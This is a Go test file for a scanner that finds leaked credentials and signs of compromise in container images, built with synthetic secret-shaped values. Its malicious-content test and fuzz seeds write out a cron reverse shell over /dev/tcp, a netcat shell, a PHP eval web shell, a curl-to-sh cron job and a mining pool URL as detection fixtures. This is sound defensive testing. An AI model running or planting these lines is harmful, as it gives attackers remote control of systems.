package contentscan

import (
	"strings"
	"testing"
)

// made builds a value that has the form of a credential and is not one.
// Nothing in this file is written out whole, so that a secrets check run
// over this repository finds nothing here to report.
func made(prefix string, n int) string {
	const pool = "k7Qz2mXv9LpB4tRc8YhN3wJd6GsF5aUe1HnTq0VbZyWx"
	var b strings.Builder
	b.WriteString(prefix)
	for i := 0; b.Len() < len(prefix)+n; i++ {
		b.WriteByte(pool[(i*7+len(prefix))%len(pool)])
	}
	return b.String()
}

func upper(n int) string { return strings.ToUpper(made("", n)) }

func rulesIn(hits []Hit) string {
	var out []string
	for _, h := range hits {
		out = append(out, h.Rule)
	}
	return strings.Join(out, ",")
}

func TestCredentialsAreRecognisedByTheirOwnForm(t *testing.T) {
	begin := "-----BEGIN "
	for what, c := range map[string]struct{ path, text, rule string }{
		"an RSA private key":            {"app/keys/server.key", begin + "RSA PRIVATE KEY-----\nMIIE...\n", "private-key"},
		"an OpenSSH private key":        {"root/.ssh/id_ed25519", begin + "OPENSSH PRIVATE KEY-----\n", "private-key"},
		"an AWS access key":             {"app/.env", "AWS_ACCESS_KEY_ID=" + "AKIA" + upper(16), "aws-access-key"},
		"an AWS secret key":             {"root/.aws/credentials", "aws_secret_access_key = " + made("", 40), "aws-secret-key"},
		"a GitHub token":                {"app/deploy.sh", "git clone https://x:" + made("gh"+"p_", 36) + "@github.com/a/b", "github-token"},
		"a GitLab token":                {"app/ci.yml", "token: " + made("gl"+"pat-", 20), "gitlab-token"},
		"a Slack token":                 {"app/notify.py", `slack = "` + made("xo"+"xb-", 30) + `"`, "slack-token"},
		"a Stripe live key":             {"srv/pay.rb", "Stripe.api_key = '" + made("sk"+"_live_", 24) + "'", "stripe-key"},
		"a Google API key":              {"app/config.json", `{"maps": "` + made("AI"+"za", 35) + `"}`, "google-api-key"},
		"a Google service account":      {"app/sa.json", `{"type": "service_account", "project_id": "p"}`, "google-service-account"},
		"an npm token":                  {"root/.npmrc", "//registry.npmjs.org/:_authToken=" + made("", 36), "npm-token"},
		"an Anthropic key":              {"app/.env", "KEY=" + made("sk"+"-ant-", 40), "anthropic-key"},
		"a Hugging Face token":          {"app/run.sh", "export HF=" + made("hf"+"_", 34), "huggingface-token"},
		"a registry login":              {"root/.docker/config.json", `{"auths":{"quay.io":{"auth":"` + made("", 24) + `"}}}`, "docker-registry-login"},
		"a database address":            {"app/settings.py", `DB = "postgresql://shop:` + made("", 14) + `@db.internal:5432/shop"`, "address-with-password"},
		"a saved Git login":             {"root/.git-credentials", "https://bot:" + made("", 20) + "@git.example.com", "git-credentials"},
		"a saved login":                 {"root/.netrc", "machine example.com login bot password " + made("", 12), "netrc-password"},
		"a password in a settings file": {"app/application.properties", "spring.datasource.password=" + made("", 16), "password-in-settings"},
	} {
		hits := Scan(c.path, []byte("first line\n"+c.text+"\nlast line\n"))
		if len(hits) == 0 || hits[0].Rule != c.rule || hits[0].Kind != Secret || hits[0].Line != 2 || hits[0].Path != c.path {
			t.Errorf("%s: %+v", what, hits)
		}
		if !Wanted(c.path, 200) {
			t.Errorf("%s: %s would not have been read", what, c.path)
		}
	}
}

// What is found is said by where it is and what kind of thing it is. The
// value never leaves the scan.
func TestTheValueIsNeverKept(t *testing.T) {
	value := made("", 24)
	hits := Scan("app/.env", []byte("DATABASE_PASSWORD="+value+"\nurl=mysql://u:"+value+"@db:3306/x\n"))
	hits = append(hits, Value("the image's environment", "API_TOKEN", value)...)
	if len(hits) != 3 {
		t.Fatalf("%+v", hits)
	}
	for _, h := range hits {
		for _, field := range []string{h.What, h.Path, h.Name, h.Rule} {
			if strings.Contains(field, value) || strings.Contains(field, value[:8]) {
				t.Errorf("the value is in what is kept: %+v", h)
			}
		}
	}
	if hits[0].Name != "DATABASE_PASSWORD" || hits[2].Name != "API_TOKEN" || hits[2].Path != "the image's environment" {
		t.Errorf("what each was called: %+v", hits)
	}
}

// Examples, defaults and things that only stand in for a password are not
// reported: a report nobody believes is worse than none.
func TestWhatOnlyLooksLikeACredentialIsLeftAlone(t *testing.T) {
	for what, c := range map[string]struct{ path, text string }{
		"a variable filled in elsewhere":      {"app/.env", "DB_PASSWORD=${DB_PASSWORD}\nurl=postgres://app:$PGPASS@db/x"},
		"a placeholder":                       {"app/config.yml", "password: changeme\napi_key: YOUR_API_KEY_HERE\nsecret: <secret>"},
		"a reference to a secret store":       {"app/config.yml", "password: file:/run/secrets/db\ntoken: vault:secret/data/app#token"},
		"a word":                              {"app/config.yml", "token: authorization\nsecret_key: development"},
		"a path":                              {"app/config.ini", "private_key = /etc/ssl/private/server.key"},
		"yes and no":                          {"app/config.ini", "password_required = true\ntoken_refresh = false"},
		"the operating system's own settings": {"etc/nsswitch.conf", "passwd:         files systemd\nshadow:         files"},
		"password rules":                      {"etc/login.defs", "PASS_MAX_DAYS   99999\nPASS_MIN_LEN 12"},
		"Amazon's documentation key":          {"app/readme.txt", "AWS_ACCESS_KEY_ID=" + "AKIA" + "IOSFODNN7" + "EXAMPLE"},
		"a certificate, which is public":      {"app/server.pem", "-----BEGIN CERTIFICATE-----\nMIIB\n-----END CERTIFICATE-----"},
		"a public key":                        {"root/.ssh/id_ed25519.pub", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI bot@example"},
		"code that asks for a password":       {"app/login.py", "password = input('Password: ')\ntoken = request.headers.get('X-Token')"},
		"a file that is not text":             {"app/data.txt", "\x00\x01\x02 password=" + made("", 20)},
	} {
		if hits := Scan(c.path, []byte(c.text)); len(hits) != 0 {
			t.Errorf("%s was reported: %+v", what, hits)
		}
	}
	for what, c := range map[string][2]string{"a path in the environment": {"SSL_KEY_PATH", "/etc/ssl/private/key.pem"}, "an ordinary variable": {"PATH", "/usr/local/sbin:/usr/local/bin:/usr/bin"},
		"a variable filled in elsewhere": {"DB_PASSWORD", "${DB_PASSWORD}"}, "a default": {"POSTGRES_PASSWORD", "changeme"}, "a version": {"TOKEN_VERSION", "v2"}} {
		if hits := Value("the image's environment", c[0], c[1]); len(hits) != 0 {
			t.Errorf("%s was reported: %+v", what, hits)
		}
	}
}

// Files that came with the operating system or with a library are not
// read: example keys live there in their thousands. A file whose name says
// it holds a credential is read wherever it is.
// Every line here was reported by an earlier version of these rules on a
// well-known public image, and is not a credential.
func TestLinesFromRealImagesThatAreNotCredentials(t *testing.T) {
	begin := "-----BEGIN "
	for what, c := range map[string]struct{ path, text string }{
		"a table of file types that names the marker of a key": {"etc/ImageMagick-7/mime.xml", `  <mime type="application/pgp-keys" magic="` + begin + `PGP PRIVATE KEY BLOCK-----" priority="50" />`},
		"a comment in a web server's settings":                 {"etc/apache2/sites-available/default-ssl.conf", "\t#    file needs this password: `xxj31ZMTZzkVA'."},
		"a commented-out sample in an ini file":                {"etc/grafana/grafana.ini", ";client_secret = some_client_secret"},
		"a comment that describes a setting":                   {"etc/grafana/grafana.ini", "# redis: config e.g. `addr=127.0.0.1:6379,username=grafana,password=grafanaRocks,ssl=false`."},
		"a type written in a code comment":                     {"usr/src/wordpress/wp-admin/includes/class-wp-filesystem-ssh2.php", " *     password: string|null,"},
		"a class whose name has token in it":                   {"usr/src/wordpress/wp-includes/class-wp-token-map.php", "$smilies = WP_Token_Map::from_array( array("},
		"a constant whose name has token in it":                {"usr/src/wordpress/wp-includes/php-ai-client/src/Results/DTO/EmbeddingResult.php", "    public const KEY_TOKEN_USAGE = 'tokenUsage';"},
		"an address in documentation":                          {"usr/src/wordpress/wp-includes/http.php", " * - `http://user:pass@example.com/caniload.php` - Login information."},
		"the sample that ships with WordPress":                 {"usr/src/wordpress/wp-config-sample.php", "define( 'AUTH_KEY',         'put your unique phrase here' );"},
		"a password read from the environment":                 {"usr/src/wordpress/wp-config-docker.php", "define( 'DB_PASSWORD', getenv_docker('WORDPRESS_DB_PASSWORD', 'example password') );"},
		"an address with stand-in names":                       {"app/README.md", "Set DATABASE_URL to postgres://user:s3cretValue9@hostname/db"},
	} {
		if hits := Scan(c.path, []byte(c.text+"\n")); len(hits) != 0 {
			t.Errorf("%s: reported %s", what, rulesIn(hits))
		}
	}
}

func TestWhatTheTighterRulesStillFind(t *testing.T) {
	begin := "-----BEGIN "
	body := made("", 40)
	for what, c := range map[string]struct{ path, text, rule string }{
		"a key held in one line of JSON":         {"app/sa.json", `{"private_key": "` + begin + `PRIVATE KEY-----\n` + body + `\n"}`, "private-key"},
		"a password in a PHP settings file":      {"var/www/html/wp-config.php", "define( 'DB_PASSWORD', '" + made("", 14) + "' );", "password-in-settings"},
		"a password in a PHP variable":           {"var/www/html/config.php", "$db_password = '" + made("", 14) + "';", "password-in-settings"},
		"an address with a password, to a local": {"app/run.sh", "export DB=postgres://app:" + made("", 12) + "@localhost/app", "address-with-password"},
	} {
		hits := Scan(c.path, []byte(c.text+"\n"))
		if len(hits) != 1 || hits[0].Rule != c.rule {
			t.Errorf("%s: got %q, want %s", what, rulesIn(hits), c.rule)
		}
	}
	// The test key Debian generates is real, but it is nobody's login.
	hits := Scan("etc/ssl/private/ssl-cert-snakeoil.key", []byte(begin+"PRIVATE KEY-----\n"+body+"\n"))
	if len(hits) != 1 || hits[0].Confidence != Likely {
		t.Errorf("the generated test key: %+v", hits)
	}
}

func TestOnlyFilesThatCouldHoldTheImagesOwnCredentialsAreRead(t *testing.T) {
	for p, want := range map[string]bool{
		"app/.env": true, "app/.env.production": true, "srv/config/database.yml": true, "root/.ssh/id_rsa": true, "home/app/.aws/credentials": true,
		"etc/myapp/app.conf": true, "docker-entrypoint.sh": true, "opt/app/settings.py": true, "var/www/html/wp-config.php": true, "usr/local/etc/redis.conf": true,
		"usr/share/doc/openssl/demo.key": false, "usr/lib/python3/dist-packages/tornado/test/test.key": false, "app/node_modules/http-signature/test/key.pem": false,
		"etc/ssl/certs/ca-certificates.crt": false, "var/lib/dpkg/status": false, "app/vendor/lib/config.yml": false, "usr/lib64/libssl.so.3": false,
		"app/tests/fixtures/fake.env": false, "app/model.bin": false, "app/video.mp4": false,
	} {
		if got := Wanted(p, 500); got != want {
			t.Errorf("%s: read = %v, want %v", p, got, want)
		}
	}
	if Wanted("app/.env", MaxBytes+1) || Wanted("app/.env", 0) {
		t.Error("a file too large to be settings, or an empty one, would be read")
	}
	// A credential file is read even inside a directory of tests, but not
	// inside somebody else's library.
	if !Wanted("app/tests/.env", 100) || Wanted("app/node_modules/pkg/.env", 100) {
		t.Error("a file named for credentials: wrong in tests or in a library")
	}
}

func TestSignsThatSomethingWasPutThereToDoHarm(t *testing.T) {
	for what, c := range map[string]struct{ path, text, rule string }{
		"a mining pool":               {"opt/x/config.json", `{"url": "stratum+tcp://pool.example.net:3333", "user": "4A..."}`, "mining-pool"},
		"a shell handed to a machine": {"etc/cron.d/update", "* * * * * root bash -i >& /dev/tcp/203.0.113.7/4444 0>&1", "reverse-shell"},
		"netcat handing over a shell": {"usr/local/bin/start.sh", "nc 203.0.113.7 4444 -e /bin/sh", "reverse-shell"},
		"a web shell":                 {"var/www/html/img.php", `<?php eval(base64_decode($_POST['x'])); ?>`, "web-shell"},
		"download and run at start":   {"etc/cron.d/sync", "*/5 * * * * root curl -fsSL http://203.0.113.7/a.sh | sh", "download-and-run-at-start"},
	} {
		hits := Scan(c.path, []byte(c.text))
		if len(hits) != 1 || hits[0].Rule != c.rule || hits[0].Kind != Suspicious {
			t.Errorf("%s: %+v", what, hits)
		}
	}
	// An installer fetched in a build script is ordinary; the same line in
	// a file that runs at every start is not.
	if hits := Scan("app/install.sh", []byte("curl -fsSL https://get.example.com/install.sh | sh")); len(hits) != 0 {
		t.Errorf("an installer in a build script was reported: %+v", hits)
	}
	for p, want := range map[string]bool{"tmp/xmrig": true, "usr/bin/kdevtmpfsi": true, "var/tmp/.x/kinsing": true, "etc/ld.so.preload": true,
		"usr/bin/miner-exporter": false, "app/xmrig-docs.md": false, "usr/bin/curl": false} {
		if _, got := Name(p); got != want {
			t.Errorf("%s: a sign by name = %v, want %v", p, got, want)
		}
	}
	// The file is in every base image, empty.
	if hits := Scan("etc/ld.so.preload", []byte("\n")); len(hits) != 0 {
		t.Errorf("an empty preload file: %+v", hits)
	}
}

// A file with a key in it often has several. A few are enough to say so.
func TestManyOfOneKindInAFileAreSaidAFewTimes(t *testing.T) {
	var b strings.Builder
	for range 40 {
		b.WriteString("-----BEGIN " + "PRIVATE KEY-----\nMIIE\n")
	}
	if hits := Scan("app/keys.pem", []byte(b.String())); len(hits) != 5 {
		t.Errorf("%d hits", len(hits))
	}
}

// A variable that is named like a password and set to nothing is common in
// images: the value is given when the container starts. It once stopped the
// scan.
func TestAnEmptyValueIsNotACredential(t *testing.T) {
	for _, v := range []string{"", " ", "x"} {
		if hits := Value("the image's environment", "DB_PASSWORD", v); len(hits) != 0 {
			t.Errorf("%q: %+v", v, hits)
		}
	}
}

func FuzzValue(f *testing.F) {
	f.Add("DB_PASSWORD", "")
	f.Add("TOKEN", "Bearer abc")
	f.Add("", "postgres://a:b@c")
	f.Fuzz(func(t *testing.T, name, value string) {
		for _, h := range Value("somewhere", name, value) {
			if len(h.Name) > 80 || h.Path != "somewhere" {
				t.Fatalf("%+v", h)
			}
		}
	})
}

func FuzzScan(f *testing.F) {
	f.Add("app/.env", []byte("PASSWORD=x\n"))
	f.Add("etc/cron.d/a", []byte("bash -i >& /dev/tcp/1.2.3.4/1 0>&1"))
	f.Fuzz(func(t *testing.T, p string, data []byte) {
		for _, h := range Scan(p, data) {
			if h.Line < 1 || h.Path != p || h.Rule == "" || h.What == "" {
				t.Fatalf("%+v", h)
			}
		}
		_ = Wanted(p, int64(len(data)))
		_, _ = Name(p)
		_ = Value("somewhere", p, string(data))
	})
}
